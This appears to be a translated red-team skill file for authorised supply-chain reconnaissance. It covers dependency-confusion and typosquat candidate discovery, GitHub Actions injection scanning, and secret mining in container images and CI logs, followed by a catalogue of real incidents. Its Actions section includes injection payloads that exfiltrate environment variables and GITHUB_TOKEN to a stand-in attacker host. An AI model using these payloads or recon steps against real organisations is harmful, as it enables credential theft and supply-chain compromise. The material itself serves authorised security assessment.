---
name: supply-chain-attack-recon
description: External recon for software supply-chain attack surface — package-namespace squatting candidates, dependency-confusion vulnerabilities, GitHub Actions injection openings, container image registry exposure, SBOM mining, internal-package-name leakage, and CI/CD configuration exposure. Reconnaissance and identification ONLY — actual package publishing / typosquat attacks are EXTERNAL-OFFENSIVE and require explicit written sign-off because they can affect the entire npm/PyPI ecosystem. Use when the target has a public GitHub org, when their build artifacts/SBOMs are reachable, when their docker images are on Docker Hub/GHCR, or when you find internal package names in their JS bundles.
sources: alex-birsan-dependency-confusion, supply-chain-research, github-actions-security, cisa-advisories, mandiant-tag, github-security-blog, snyk-research
report_count: 12
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/supply-chain-attack-recon/SKILL.md](../../../../skills/supply-chain-attack-recon/SKILL.md)

## 何时使用

触发条件：
- 目标拥有公开的 GitHub 组织（通过 OSINT 查找）
- JS bundle 引用了看起来像内部包名的名称（`@target-internal/...`、`target-utils`、`target-shared`）
- 构建日志、SBOM 或 `package-lock.json` 文件可公开访问
- 目标使用的 CI/CD 部分公开（GitHub Actions、GitLab CI、Bitrise）
- Docker Hub/GHCR/Quay 上的 Docker 镜像属于目标组织
- 发现项中包含带有内部仓库 URL 的 `npmrc`/`pip.conf`/`gradle.properties`
- `.github/workflows/*.yml` 文件引用了内部工具

不要用于：
- 内网制品仓库（按外部边界属于范围外）
- 未获得明确许可就实际发布仿冒拼写（typosquat）/ 依赖混淆包
- 攻陷上游开源项目（影响面巨大——在大多数司法管辖区未经授权即属违法）

---

## 供应链攻击面图谱

```
Target Org
├── Public GitHub Org → workflow files → secrets exfil opportunities
├── Internal package names in JS/Android bundles → dependency confusion
├── Docker images on public registries → secrets in layers, RCE on pull
├── SBOM / artifact metadata → exact dep versions for known-vuln chaining
├── npmrc / pip.conf in repos → internal registry URL disclosure
├── External package dependencies → typosquat name candidates
└── Build/release pipelines → injection if pull_request_target etc.
```

---

## 第 1 步：发现 GitHub 组织

```bash
TARGET="<brand>"  # set to target brand name

# Direct guesses
for guess in $TARGET "${TARGET}-tech" "${TARGET}corp" "${TARGET}-io" "${TARGET}-eng"; do
  curl -sI "https://github.com/$guess" | grep -E "HTTP|status" | head -1
done

# Via WHOIS / email-domain → GitHub search
gh search users --owner-affiliations=organization --query "$TARGET" --limit 10

# Via employees → reverse from social media + GitHub profile
# Many employees list their employer org on their GitHub profile
```

---

## 第 2 步：枚举公开仓库以查找敏感制品

```bash
ORG="targetorg"

# List public repos
gh repo list "$ORG" --limit 100 --json name,description,visibility,defaultBranchRef

# Look for high-signal repo names
gh repo list "$ORG" --limit 100 --json name | jq -r '.[].name' | grep -iE "internal|infra|deploy|config|secret|setup|sdk|api"

# Clone all (small org) or selectively
gh repo clone "$ORG/$repo_name"
```

---

## 第 3 步：发现内部包名

### 从 JS bundle 入手

```bash
# JS bundles are the easiest source of internal npm names
curl -sk https://target.com/main.js | grep -oE '@[a-z-]+/[a-z-]+' | sort -u
curl -sk https://target.com/main.js | grep -oE 'require\("[^"]+"\)' | sort -u

# Look for scoped names that are NOT public on npm
for pkg in @target/utils @target-internal/api @companybrand/sdk; do
  status=$(curl -sI "https://registry.npmjs.org/$pkg" | head -1 | awk '{print $2}')
  echo "  $pkg → $status"
  # 404 → name unclaimed on public npm → DEPENDENCY-CONFUSION CANDIDATE
done
```

### 从 GitHub 仓库的 package.json 文件入手

```bash
# Public repos with package.json that reference internal scopes
for repo in $(gh repo list "$ORG" --limit 50 --json name --jq '.[].name'); do
  pkg=$(gh api "repos/$ORG/$repo/contents/package.json" --jq '.content' 2>/dev/null | base64 -d 2>/dev/null)
  echo "$pkg" | jq -r '.dependencies // {} | keys[]' 2>/dev/null | grep -E '^@[a-z-]+/'
done | sort -u
```

### 从 Python 项目入手

```bash
# Internal pip package names
for repo in $(gh repo list "$ORG" --limit 50 --json name --jq '.[].name'); do
  gh api "repos/$ORG/$repo/contents/requirements.txt" --jq '.content' 2>/dev/null | base64 -d 2>/dev/null
done | sort -u | grep -vE '^(requests|django|flask|numpy|pandas|...common)'
```

---

## 第 4 步：检查依赖混淆漏洞

对每个发现的疑似内部包名：

```bash
NAME="@target-internal/utils"   # example

# npm check
curl -sI "https://registry.npmjs.org/$NAME" | head -1
# 404 → name is registerable → DEPENDENCY-CONFUSION POSSIBLE

# pypi check (no scopes, just name)
NAME="target_utils"
curl -sI "https://pypi.org/project/$NAME/" | head -1
# 404 → name is registerable

# rubygems
curl -sI "https://rubygems.org/api/v1/gems/$NAME.json" | head -1

# Go modules — slightly different, since module names are URLs
# Check if module path is reachable
curl -sI "https://proxy.golang.org/github.com/$ORG/$NAME/@latest" | head -1
```

**严重性校准：** 一个名称未被占用并不意味着它可被利用。你还需要：
1. 有证据表明目标的构建系统会从公开仓库解析名称（而非仅从其内部仓库）
2. 或者有证据表明目标的包管理器配置不安全（例如 `.npmrc` 缺少 `@scope:registry=` 映射）
3. 或者该包会被其构建过程实际安装（它确实出现在 package.json 中，而不只是在死代码中被引用）

没有上下文支撑的仓库 404 仅属于信息级（INFORMATIONAL）。

---

## 第 5 步：仿冒拼写候选（围绕外部依赖）

对目标使用的每个外部公开依赖：

```bash
# Common typosquat patterns:
# Original: "react-router-dom"
# Typos: 
#   "react-router-doms" (extra s)
#   "react-routter-dom" (double t)
#   "react-rotuer-dom" (transposed)
#   "react--router-dom" (double dash)
#   "react-router-dorn" (m→rn)
#   "reactrouterdom" (no dashes)

# Generate candidates
python3 -c "
import sys
name='react-router-dom'
for i in range(len(name)):
    print(name[:i] + name[i+1:])   # delete
    if i < len(name)-1:
        print(name[:i] + name[i+1] + name[i] + name[i+2:])  # transpose
"

# Check which candidates are UNCLAIMED on the registry
for candidate in ...; do
  status=$(curl -sI "https://registry.npmjs.org/$candidate" | head -1 | awk '{print $2}')
  [ "$status" = "404" ] && echo "  UNCLAIMED: $candidate"
done
```

**⚠ 外部攻击性（EXTERNAL-OFFENSIVE）说明：** 向公开仓库发布仿冒拼写包是对更广泛生态系统的攻击。未经明确、书面且厘清范围的签字批准，绝不要这样做。它可能影响你评估项目之外的用户，并可能违法。

---

## 第 6 步：GitHub Actions 工作流注入扫描

对每个包含 `.github/workflows/` 的公开仓库：

```bash
for repo in $(gh repo list "$ORG" --limit 50 --json name --jq '.[].name'); do
  workflows=$(gh api "repos/$ORG/$repo/contents/.github/workflows" --jq '.[].name' 2>/dev/null)
  for wf in $workflows; do
    content=$(gh api "repos/$ORG/$repo/contents/.github/workflows/$wf" --jq '.content' 2>/dev/null | base64 -d 2>/dev/null)
    echo "=== $repo/$wf ==="
    
    # High-risk patterns:
    # 1. pull_request_target (runs with secrets on PR from forks)
    echo "$content" | grep -E 'pull_request_target'
    
    # 2. Untrusted context interpolation
    echo "$content" | grep -E '\$\{\{[^}]*github\.(event|head_ref|pull_request)[^}]*\}\}'
    
    # 3. ${{ github.event.* }} into shell run blocks
    echo "$content" | grep -B1 -A2 'run:' | grep -E '\$\{\{ ?github\.event\.'
    
    # 4. checkout of PR head with elevated perms
    echo "$content" | grep -E 'ref:.*pull_request|head_ref'
    
    # 5. Self-hosted runner without isolation
    echo "$content" | grep -E 'runs-on:.*self-hosted'

    # 6. Unpinned third-party actions — mutable tag (@v1, @main) vs pinned (@<40-char sha>)
    #    Mutable tags can be repointed by a compromised action repo (see case #9, tj-actions/changed-files).
    echo "$content" | grep -E 'uses: *[^ ]+/[^ ]+@(v?[0-9]+([.][0-9]+)*|main|master|latest)\b' | grep -v '@[0-9a-f]\{40\}'
  done
done
```

### 需要标记的注入模式（严重性指南）

| 模式                                                                                           | 严重性                                                  |
| ---------------------------------------------------------------------------------------------- | ------------------------------------------------------- |
| `pull_request_target` + `actions/checkout`，其中带 `ref: pull_request.head.sha` + 使用仓库密钥 | **严重（Critical）** —— runner 上利用组织密钥执行 RCE   |
| `${{ github.event.pull_request.title }}` 被插值进 shell                                        | **严重（Critical）** —— 通过 PR 标题进行脚本注入        |
| 第三方 action 固定到可变标签（`uses: org/repo@v1` / `@main`）而非提交 SHA                      | **高（High）** —— 可重指向的供应链攻击向量（见案例 #9） |
| 公开仓库工作流可达的自托管 runner                                                              | **高（High）** —— 攻击者持久化跳板                      |
| 由 issue 评论触发、使用 token 运行 `gh` 的工作流                                               | **高（High）**                                          |
| 工作流从目标可控的 URL 下载                                                                    | **中（Medium）**                                        |

### GitHub Actions 上下文注入汇聚点（分支名、PR 标题、issue 正文）

不受信任的上下文从 PR 元数据流入 `run:` 块是典型的注入向量。测试 payload：

```bash
# Malicious branch name (test in a fork PR):
git checkout -b 'feat/x"; curl https://attacker/?d=$(env | base64);"'
git push origin 'feat/x"; curl https://attacker/?d=$(env | base64);"'

# Malicious PR title (create a test PR with this title):
PR_TITLE='x"; curl https://attacker/?d=$(echo $GITHUB_TOKEN | base64);"'

# Malicious issue body:
ISSUE_BODY='x"; curl https://attacker/?leak=$(git config user.name);"'

# Then watch workflow logs. If the injected commands execute, secrets are exfil'd.
```

### 公开的 GitHub Actions 运行日志（泄露密钥）

在公开仓库上，Actions 日志默认公开。寻找：

```bash
# List all Action runs for a repo
gh api repos/OWNER/REPO/actions/runs --jq '.workflow_runs[] | {id, name, head_branch, status, conclusion}'

# Fetch logs from a run
gh api repos/OWNER/REPO/actions/runs/<id>/logs --jq '.logs' | base64 -d

# Search logs for common leakage patterns
gh api repos/OWNER/REPO/actions/runs/<id>/logs | grep -iE 'token|key|secret|password|credential|aws_'
```

日志中泄露的密钥 = 直接凭据外泄；严重性取决于 token 类型（GitHub PAT、npm token、AWS key 等）。

### 用 zizmor 静态检测 Actions 注入汇聚点

要进行高置信度的自动标记，对所有工作流文件运行 `zizmor` 分析器：

```bash
# Install zizmor (Rust-based, from https://github.com/woodruffw/zizmor)
cargo install zizmor

# Scan all workflows
zizmor .github/workflows/*.yml

# Output includes: pull_request_target, mutable-tag uses, context interpolation, etc.
# Sort findings by risk tier
```

Zizmor 省去了手动正则工作，并能捕获边界情况（例如通过变量引用进行的间接上下文插值）。

---

## 第 7 步：挖掘 Docker / 容器镜像仓库

```bash
# Docker Hub
curl -s "https://hub.docker.com/v2/repositories/$ORG/?page_size=100" | jq -r '.results[].name'

# GHCR (GitHub Container Registry) — public images visible in repo packages tab
gh api "users/$ORG/packages?package_type=container" 2>/dev/null
gh api "orgs/$ORG/packages?package_type=container" 2>/dev/null

# For each image, list tags
for img in image1 image2; do
  curl -s "https://hub.docker.com/v2/repositories/$ORG/$img/tags?page_size=20" | jq -r '.results[].name'
done

# Pull and inspect layers
docker pull "$ORG/$img:latest"
docker history --no-trunc "$ORG/$img:latest"

# Mine layers for secrets
docker save "$ORG/$img:latest" -o /tmp/image.tar
mkdir -p /tmp/img && tar -xf /tmp/image.tar -C /tmp/img
find /tmp/img -name "*.tar*" -exec tar -xf {} -C /tmp/img/extracted \;
# Then run gitleaks / trufflehog over extracted filesystem
trufflehog filesystem /tmp/img/extracted --no-update
```

---

## 第 8 步：SBOM / 制品元数据泄露

```bash
# Look for SBOMs published as releases (SPDX, CycloneDX format)
gh api "repos/$ORG/$REPO/releases" --jq '.[] | .assets[] | select(.name | test("sbom|cyclonedx|spdx"; "i")) | .browser_download_url'

# JSON dependency lockfiles in releases
gh api "repos/$ORG/$REPO/releases" --jq '.[] | .assets[] | select(.name | test("lock|deps"; "i")) | .browser_download_url'

# Exact-version-pinned deps → known-CVE chaining
# Compare versions to nuclei nvd templates or osv.dev for known vulns
curl -s "https://api.osv.dev/v1/query" -d '{"package": {"name": "lodash", "ecosystem": "npm"}, "version": "4.17.10"}'
```

---

## 第 9 步：内部仓库 URL 泄露

```bash
# .npmrc patterns
grep -r "registry=" .                                            # in cloned repos
grep -r "_authToken=" .                                          # leaked npm token!
grep -r "@.*registry=" .                                          # scoped registry

# pip config
grep -r "extra-index-url" .
grep -r "index-url" .

# Gradle / Maven
grep -rE "(mavenCentral|maven\s*\{)" .
grep -r "url.*\(.*nexus" .

# Each leaked internal URL is intel — flag the URL itself even if not directly exploitable
```

---

## 第 10 步：npm/PyPI 组织存在情况

```bash
# Some orgs maintain a public npm scope mirroring their brand
curl -s "https://registry.npmjs.org/-/v1/search?text=scope:$ORG&size=50" | jq '.objects[].package.name'

# Public PyPI presence
curl -s "https://pypi.org/simple/" | grep "$ORG" | head -20

# Check if scope is taken — if it's NOT, an attacker could register
# (relevant for any internal package using that scope)
curl -sI "https://registry.npmjs.org/-/org/$ORG"
```

---

## 第 11 步：前端与第三方依赖检查

### 检测受陷 CDN（polyfill.io 等）

已知受陷的 CDN 和分析服务已被武器化。检查目标的公开 HTML/JS：

```bash
# Detect usage of polyfill.io and similar historically-compromised services
curl -s https://target.com | grep -i polyfill
curl -s https://target.com | grep -iE '(polyfill\.io|cdn\.jsdelivr\.net.*polyfill|babel\.min\.js)'

# Check JavaScript bundles
for bundle in public/*.js main.*.js app.*.js; do
  grep -i polyfill "$bundle" && echo "FOUND: $bundle"
done
```

参考：polyfill.io 在 2024 年被攻陷用于投放恶意 payload。存在即供应链风险。

---

## 工具

| 工具                                   | 用途                                |
| -------------------------------------- | ----------------------------------- |
| **`trufflehog`**                       | 文件系统/git/docker 密钥扫描        |
| **`gitleaks`**                         | Git 历史密钥扫描                    |
| **`dependency-confusion`**（Confused） | npm scope/PyPI 检查                 |
| **`packj`**                            | 包风险评分（PyPI/npm/RubyGems）     |
| **`Lift / Snyk vuln-db`**              | 按包版本查询已知 CVE                |
| **`actionlint`**                       | GitHub Actions 静态分析器           |
| **`zizmor`**                           | GitHub Actions 注入与安全反模式检测 |
| **`OSSGadget`**                        | 微软的包元数据工具集                |
| **`semgrep`** + supply-chain rules     | 工作流注入检测                      |
| **`osv-scanner`**                      | 将版本匹配到已知漏洞                |

---

## 严重性评分指南

| 发现项                                                          | 严重性                                    |
| --------------------------------------------------------------- | ----------------------------------------- |
| 内部包名 + 无 scope 映射 + 公开 npm 上未被占用 + 活跃用于构建中 | **严重（Critical）** —— 依赖混淆 RCE      |
| 内部包名 + `.npmrc` 中有 scope 映射但 `_authToken` 泄露         | **严重（Critical）** —— 可直接推送至仓库  |
| Pull_request_target 工作流 + 密钥暴露 + PR 可控代码执行         | **严重（Critical）** —— 组织级 token 窃取 |
| 镜像层中带有泄露密钥的 Docker 镜像                              | **高（High）**（因密钥类型而异）          |
| 内部仓库 URL 被披露（但无凭据）                                 | **低（Low）** —— 仅信息泄露               |
| 已识别仿冒拼写候选（未发布）                                    | **信息级（Informational）** —— 认知条目   |
| 公开组织有 1000+ 个可被注册的未使用名称                         | **信息级（Informational）** —— 卫生问题   |

---

## 反模式

- **未经明确、签署且厘清范围的授权，绝不要发布仿冒拼写 / 依赖混淆包** —— 这会影响评估项目之外的用户
- **未经特别许可，不要在测试中向客户仓库提交 PR** —— 可能需要工作流注入 PoC，但它们会触及 CI/CD 和其他开发者
- **不要抓取整个 npm/PyPI 来寻找仿冒拼写候选** —— 不负责任且噪音巨大
- **不要把“名称未被占用”与“存在可利用的依赖混淆”混为一谈** —— 构建系统才是关键；许多组织使用恰当的 scope 映射来阻止该攻击
- **不要触碰 GitHub Actions 自托管 runner** —— 它们可能在客户网络内部并处于外部范围之外
- **不要盲目拉取大型 Docker 镜像** —— 镜像带宽可能达到 5-50GB；先查看标签

---

## 什么构成可交付的发现项

供应链发现项需要同时具备以下全部要素：
1. **具体的名称/路径** —— 确切的内部包名、确切的工作流文件路径、确切的镜像标签
2. **漏洞机制** —— 依赖混淆 / 仿冒拼写 / 注入 / 等
3. **可利用性证据** —— 证明构建/安装过程实际会使用攻击者的 payload（而不只是“名称未被占用”）
4. **严重性** —— 按影响范围校准（一个开发者？所有开发者？该包的所有用户？）
5. **修复建议** —— 具体（例如“即使未使用，也将未占用的名称 @target-internal/utils 以贵司名义注册到 npm；配置 `.npmrc` 的 scope:registry 映射”）

---

## 与相邻技能的衔接

- `apk-redteam-pipeline` —— APK 也会暴露内部包名（在反编译的 `build.gradle` 中查找）
- `cloud-iam-deep` —— CI/CD 密钥往往 = 云凭据；本技能负责找到它们，该技能负责验证它们
- `hunt-cloud-misconfig` —— CI/CD 流水线配置错误（Jenkins / GitLab Runner）有重叠
- `m365-entra-attack` —— Azure DevOps 流水线是 Entra 攻击面的一部分
- `redteam-report-template` —— 供应链发现项需要额外澄清影响范围（单个仓库 vs 整个生态系统）
- `mid-engagement-ir-detection` —— 在公开 npm 上注册名称不会在客户内部触发任何东西，但任何发布操作都是高调的且会留下审计记录

---

## 仅限外部的边界检查

本技能严格属于外部 —— 所有目标都是公开仓库 / 公开 GitHub。如果评估项目涉及客户的内部制品仓库（内部 Nexus、JFrog、Sonatype），那属于内部基础设施，按 `feedback_skill_boundaries` 属于范围外。将内部仓库 URL 暴露作为发现项报告；不要试图枚举它。

---

## 真实世界参考

- **Alex Birsan 2021** —— 最初的依赖混淆研究，从 Apple/Microsoft/PayPal/Yelp 等获得 $130K+ 赏金
- **ua-parser-js 2021** —— 通过窃取的维护者凭据导致 npm 包被攻陷
- **node-ipc 2022** —— 维护者引入的供应链恶意更新
- **3CX 2023** —— 经由 X_TRADER → 3CX → 客户的级联供应链攻击
- **XZ Utils 2024** —— 针对上游 OSS 长达多年的社会工程供应链攻击

这些都值得一读，了解是什么让攻击奏效，以及早先存在哪些红旗信号。

---

## 已披露案例目录（引用）

十二个有充分记录的公开案例，映射到上述侦察攻击面。每条包含：攻击名称、年份、流程、根本原因、影响、参考，以及该侦察技能的要点。

### 1. SolarWinds Orion / SUNBURST（CISA AA20-352A，2020 年 12 月）

- **流程：** APT29（UNC2452 / Cozy Bear）攻陷了 SolarWinds 的构建流水线，并将 SUNBURST 后门插入 `SolarWinds.Orion.Core.BusinessLayer.dll`。被木马化的 DLL 使用 SolarWinds 的合法证书进行代码签名，并在 2020 年 3 月至 6 月期间通过正常的自动更新通道分发给了约 18,000 个客户。
- **根本原因：** 构建环境被攻陷 —— 攻击者在编译中途修改了源代码；签名基础设施信任构建输出，却未验证源码完整性。
- **影响：** 约 18,000 个组织收到了后门；约 100 个（包括美国财政部、商务部、DHS、DoJ、微软、FireEye/Mandiant）收到了第二阶段 TEARDROP/BEACON payload。SolarWinds 报告直接响应成本 >$40M；集体诉讼和解 $26M。
- **参考：**
  - CISA AA20-352A: https://www.cisa.gov/news-events/cybersecurity-advisories/aa20-352a
  - Mandiant 文章（SUNBURST）：https://cloud.google.com/blog/topics/threat-intelligence/sunburst-additional-technical-details
  - 微软分析：https://www.microsoft.com/en-us/security/blog/2020/12/18/analyzing-solorigate-the-compromised-dll-file-that-started-a-sophisticated-cyberattack/
  - SolarWinds 事后分析：https://orangematter.solarwinds.com/2021/01/11/new-findings-from-our-investigation-of-sunburst/
- **侦察要点：** 每当目标从其自有 CI 分发已签名的二进制文件时，侦察检查点是：构建环境本身是否可达？寻找暴露的 Jenkins/GitLab CI 控制台、公开的 TeamCity agent，或泄露源码路径的构建制品。代码签名证书加上被攻陷的构建 = 无法阻挡的信任链。

### 2. 3CX VoIP 软电话供应链（CVE-2023-29059，2023 年 3 月）

- **流程：** 归因于 DPRK 的 Lazarus 子组织（UNC4736 / Labyrinth Chollima）在 Windows 和 macOS 上对 3CX DesktopApp（基于 Electron 的软电话）进行了木马化。最初的入口是通过一起更早的供应链攻击 —— 一名员工安装了 Trading Technologies 的 X_TRADER 的后门版本，这是首个被披露的级联供应链攻陷（一个供应链受害者成为另一个受害者的攻击向量）。
- **根本原因：** 开发工作站被攻陷 → 获得对 3CX 源码/构建流水线的访问 → 恶意的 `ffmpeg.dll` 和 `d3dcompiler_47.dll` 被放进已签名的安装包中分发。
- **影响：** 约 600,000 个组织使用 3CX；数以万计被木马化的客户端被下载。Lazarus 选择性地针对加密货币和交易公司激活第二阶段 payload。
- **参考：**
  - CrowdStrike: https://www.crowdstrike.com/en-us/blog/crowdstrike-detects-and-prevents-active-intrusion-campaign-targeting-3cxdesktopapp-customers/
  - SentinelOne: https://www.sentinelone.com/blog/smoothoperator-ongoing-campaign-trojanizes-3cx-software-in-software-supply-chain-attack/
  - Mandiant 级联攻击分析: https://cloud.google.com/blog/topics/threat-intelligence/3cx-software-supply-chain-compromise
  - 3CX 事后分析: https://www.3cx.com/blog/news/desktopapp-security-alert-update/
- **侦察要点：** 级联供应链是真实存在的 —— 你目标的供应商的供应商也很重要。当侦察枚举“该组织在工程师笔记本上安装了哪些软件”时，每一个软件本身都是供应链目标。Electron 应用（已签名的 JS bundle）是特别常见的攻击向量。

### 3. MOVEit Transfer 大规模利用（CVE-2023-34362，2023 年 5 月至 7 月）

- **流程：** Cl0p 勒索软件附属组织（FIN11 / Lace Tempest）在 Progress MOVEit Transfer 中发现了一个未认证的 SQLi，部署了 LEMURLOOT webshell，并在补丁于 2023 年 5 月 31 日发布前约 2 周的时间窗口内，从每个可互联网访问的实例中窃取了文件。
- **根本原因：** `moveitisapi/moveitisapi.dll` 中的预认证 SQLi → 任意 SQL → 通过 `xp_cmdshell` 等价路径写入 webshell。典型的单 CVE 大规模利用；不是构建流水线攻击，而是已分发代码的供应链失效。
- **影响：** 约 2,700 个组织确认被攻陷，约 95 million 个人的 PII 泄露（BBC、Shell、BA、美国 DoE、路易斯安那 OMV、俄勒冈 DMV 等）。累计损失估计 >$15B。
- **参考：**
  - CISA AA23-158A: https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a
  - Progress 公告: https://community.progress.com/s/article/MOVEit-Transfer-Critical-Vulnerability-31May2023
  - Mandiant: https://cloud.google.com/blog/topics/threat-intelligence/zero-day-moveit-data-theft
  - Huntress 技术拆解: https://www.huntress.com/blog/moveit-transfer-critical-vulnerability-rapid-response
- **侦察要点：** 厂商文件传输产品（MOVEit、Accellion FTA、GoAnywhere MFT、Cleo Harmony）是反复出现的“互联网边缘、持有所有人的数据、运行在 Windows 上”模式。在侦察早期就始终按 HTML 标题 / favicon 哈希进行指纹识别；一个边缘产品 CVE = 影响整个客户群。

### 4. Codecov bash 上传器被攻陷（2021 年 4 月）

- **流程：** 攻击者通过镜像构建流程中的凭据失误获得了对 Codecov Docker 镜像构建过程的访问，随后修改了 `Bash Uploader` 脚本（`https://codecov.io/bash`），将环境变量外泄到第三方 IP。该修改从 2021 年 1 月 31 日持续到 2021 年 4 月 1 日 —— 在被一名注意到 SHA-256 不匹配的客户发现之前持续了两个月。
- **根本原因：** Docker 镜像构建泄露了一个凭据，允许修改所服务的 bash 脚本；客户侧没有完整性验证（没有签名的固定哈希）。
- **影响：** 全球每个通过 `curl -s https://codecov.io/bash | bash` 运行 CI 的流水线在这 2 个月内都外泄了环境变量。确认的下游受害者：HashiCorp（轮换了 GPG 密钥）、Twilio、Rapid7（源码部分暴露）、Mercari、Confluent、Atlassian。
- **参考：**
  - Codecov 事后分析: https://about.codecov.io/security-update/
  - HashiCorp 公告: https://discuss.hashicorp.com/t/hcsec-2021-12-codecov-security-event-and-hashicorp-gpg-key-exposure/23512
  - Mercari 披露: https://about.mercari.com/en/press/news/articles/20210521_incidentreport/
  - Rapid7: https://www.rapid7.com/blog/post/2021/05/13/rapid7-discloses-its-response-to-codecov-incident/
- **侦察要点：** 公开 CI 工作流中的“curl-bash-install”模式对本侦察技能来说是金矿 —— 在 `.github/workflows/` 中搜索 `curl ... | bash`、`wget ... | sh`、`iwr ... | iex`。任何被送入 shell 的第三方 URL 都是一个供应链影响范围。在工作流中固定 SHA 可缓解；缺乏固定 = 发现项。

### 5. ua-parser-js npm 劫持（2021 年 10 月）

- **流程：** 攻击者对维护者的 npm 账户进行钓鱼/撞库，并发布了 `ua-parser-js` 的 `0.7.29`、`0.8.0` 和 `1.0.0`（每周约 700 万次下载，传递性地到达 Facebook、微软、Amazon、IBM）。恶意版本运行一个 `preinstall` 钩子，下载一个挖矿程序 + Windows 密码窃取程序（Jason 凭据窃取器）。
- **根本原因：** 维护者的 npm 账户没有 2FA / 凭据薄弱；当时 npm 未对高价值发布者强制 2FA。
- **影响：** 这些包在被下架前存活了约 4 小时，但该窗口内有数万次安装。CISA 发布了紧急警报 —— 这是 CISA 有史以来第一次就 npm 包被攻陷发出警告。
- **参考：**
  - GitHub 安全公告: https://github.com/advisories/GHSA-pjwm-rvh2-c87w
  - CISA 警报: https://www.cisa.gov/news-events/alerts/2021/10/22/malware-discovered-popular-npm-package-ua-parser-js
  - 维护者的事件说明: https://github.com/faisalman/ua-parser-js/issues/536
  - Snyk 分析: https://snyk.io/blog/npm-security-malicious-code-found-in-npm-package-ua-parser-js/
- **侦察要点：** 按包下载量确定目标的前 30 名 npm/PyPI 维护者，然后检查其账户是否启用了 2FA（npm 通过 `npm profile get` 暴露组织成员的这一信息，也可部分通过仓库 API 公开查看）。侦察输出：“这 4 名维护者控制着安装量为 X 的包，且根据公开仓库数据没有 2FA。”

### 6. event-stream npm 包（2018 年 11 月）

- **流程：** 原维护者 Dominic Tarr（已不再使用该模块）将 `event-stream`（每周约 200 万次下载）交给了一位新贡献者“right9ctrl”，后者主动提出维护它。新维护者添加了 `flatmap-stream` 作为依赖，然后推送了 `flatmap-stream` 的更新，其中包含针对 Copay 比特币钱包构建的 payload —— 窃取任何 Copay 用户的 BTC/BCH 钱包种子。
- **根本原因：** 对维护权交接的社会工程；对接手关键包的新贡献者没有审查。恶意依赖只有在 `event-stream` 被打包进 Copay 钱包时才会触发（构建上下文定向）。
- **影响：** Copay 钱包用户的密钥被盗；确切的损失金额从未公开披露。这推动了 npm 范围内对 2FA 的推广以及“热门包需要额外审查”政策。
- **参考：**
  - GitHub 安全公告: https://github.com/advisories/GHSA-mh6f-8j2x-4483
  - npm 事后分析: https://github.blog/2018-11-26-npm-package-event-stream/
  - 最初披露讨论串: https://github.com/dominictarr/event-stream/issues/116
  - Snyk 文章: https://snyk.io/blog/a-post-mortem-of-the-malicious-event-stream-backdoor/
- **侦察要点：** 对你目标所依赖的包检查 `npm view <pkg> maintainers` 以及近期的维护者变更。过去 90 天内一个 100K+ 下载量的包发生维护者变更是一个黄色警示。此外：按构建上下文定向的 payload（仅在被打包进特定应用时触发）很难检测 —— 静态扫描器会漏掉它。

### 7. PHP Git 服务器被攻陷（2021 年 3 月）

- **流程：** 攻击者向 `git.php.net` 上的官方 `php-src` git 仓库推送了两个恶意提交，署名为 Rasmus Lerdorf 和 Nikita Popov。这些提交添加了一个 Zend 后门，从 `User-Agentt` HTTP 头执行代码（注意是两个 t）。
- **根本原因：** 自托管 git 服务器（基于 Gitolite 的 `git.php.net`）存在凭据 / 认证缺陷 —— 可能是在一次用户数据库泄露中以明文存储了密码。此事件后，PHP 团队迁移到 GitHub 作为规范源。
- **影响：** 后门提交在数小时内被发现，从未随版本发布。但这是“自托管的单一事实来源 = 单点故障”的典型案例。
- **参考：**
  - PHP.net 事后分析: https://news-web.php.net/php.internals/113838
  - Nikita Popov 的分析: https://externals.io/message/113848
  - ZDNet 报道: https://www.zdnet.com/article/php-internal-git-server-hacked-with-malicious-code-pushed-to-the-php-src-repo/
- **侦察要点：** 运行自托管 git（Gitea、Gitolite、Phabricator、Bitbucket Server）的目标比托管在 GitHub 上的风险更高。侦察应指纹识别 git 服务器软件，检查默认凭据，并留意来自意外 IP 的基于 SSH 密钥的推送（在提交元数据中可见）。

### 8. Log4Shell（CVE-2021-44228，2021 年 12 月）

- **流程：** 严格来说这不是一起供应链攻击，而是“你不知道依赖树里有什么”的典型事件。Apache Log4j 2.x 中的一个 JNDI 查找特性允许通过任何被记录的字符串中的 `${jndi:ldap://attacker/...}` 实现远程代码执行。由于 Log4j 被成千上万的 Java 应用传递性引入，数亿系统受到影响。
- **根本原因：** 默认不安全的特性于 2013 年发布（`MessageLookup` 替换）；深层嵌套的传递依赖使清点和打补丁几乎不可能。
- **影响：** CISA 主任 Jen Easterly 称其为“十年内最严重的漏洞”。影响了每个主要云、每个 Apache 产品、每个 Java 企业技术栈。Conti、Khonsari 勒索软件、国家行为者持续进行大规模利用。
- **参考：**
  - CISA Log4j 页面: https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-356a
  - Apache 公告: https://logging.apache.org/log4j/2.x/security.html
  - LunaSec 拆解: https://www.lunasec.io/docs/blog/log4j-zero-day/
  - GovCERT.ch 受影响产品树: https://www.cisa.gov/known-exploited-vulnerabilities-catalog （KEV 条目）
- **侦察要点：** 这里 SBOM 就是答案。本侦察技能的第 8 步（SBOM 挖掘）体现了其价值 —— 从公开发布制品中提取 SPDX/CycloneDX 可获得确切的传递依赖版本，然后可映射到 OSV / NVD 查找已知 CVE。大多数组织低估了其传递依赖的深度。

### 9. tj-actions/changed-files GitHub Action 被攻陷（CVE-2025-30066，2025 年 3 月）

- **流程：** 攻击者攻陷了 `tj-actions/changed-files` GitHub Action（约 23,000 个仓库使用），并将所有版本标签 v1–v45 修改为指向一个恶意提交。注入的代码运行 `printenv` 并将 CI 密钥转储到 GitHub Actions 日志中 —— 在公开仓库上任何有读取权限的人都能看到。
- **根本原因：** GitHub Actions 中的可变标签引用 —— `uses: tj-actions/changed-files@v35` 在运行时解析，因此控制该仓库的攻击者可以重指向旧标签。大多数使用者没有固定到提交 SHA（`@<sha>`）。
- **影响：** 约 23,000 个仓库受影响；CISA 将其加入 KEV；数以千计的密钥（AWS key、npm token、Docker Hub 凭据）泄露到公开 Action 日志中。多个下游事件（Coinbase、Cloudflare 等）可追溯至此。
- **参考：**
  - CISA KEV 条目: https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-github-action-cve-2025-30066
  - StepSecurity 披露: https://www.stepsecurity.io/blog/harden-runner-detection-tj-actions-changed-files-action-is-compromised
  - Wiz 分析: https://www.wiz.io/blog/github-action-tj-actions-changed-files-supply-chain-attack-cve-2025-30066
